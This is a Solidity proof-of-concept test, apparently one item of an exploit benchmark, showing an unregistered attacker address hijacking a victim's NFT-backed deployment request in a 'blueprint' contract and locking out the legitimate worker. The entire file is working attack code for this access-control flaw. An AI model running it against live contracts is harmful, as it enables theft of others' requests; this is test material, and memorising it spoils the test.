// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_149_L14_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address constant ATTACKER = address(0xBAD);

    function _setupNFT() private {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(VICTIM, 1);
        nft.mint(VICTIM, 2);
    }

    function _createRequest(bytes32 pid, uint256 tokenId, string memory prop) private returns (bytes32) {
        vm.prank(VICTIM);
        return blueprint.createAgentWithNFT(pid, prop, address(0), "url", tokenId);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        _setupNFT();

        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 pA = keccak256("projectA");
        bytes32 pB = keccak256("projectB");
        bytes32 reqA = _createRequest(pA, 1, "propA");
        bytes32 reqB = _createRequest(pB, 2, "propB");

        bytes memory dataA = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pA, reqA);
        vm.startPrank(WORKER);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), dataA);
        vm.stopPrank();
        assertTrue(okBefore, "legit worker could not submit before attack");

        bytes memory dataB = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pB, reqB);
        vm.prank(ATTACKER);
        bool bypassed = _bypass("unregisteredWorkerSubmits", address(blueprint), dataB);
        assertTrue(bypassed, "attacker submit failed");

        (, address assigned) = blueprint.requestDeploymentStatus(reqB);
        assertEq(assigned, ATTACKER, "attacker not assigned");

        vm.startPrank(WORKER);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), dataB);
        vm.stopPrank();
        assertFalse(okAfter, "operation still works");
    }
}
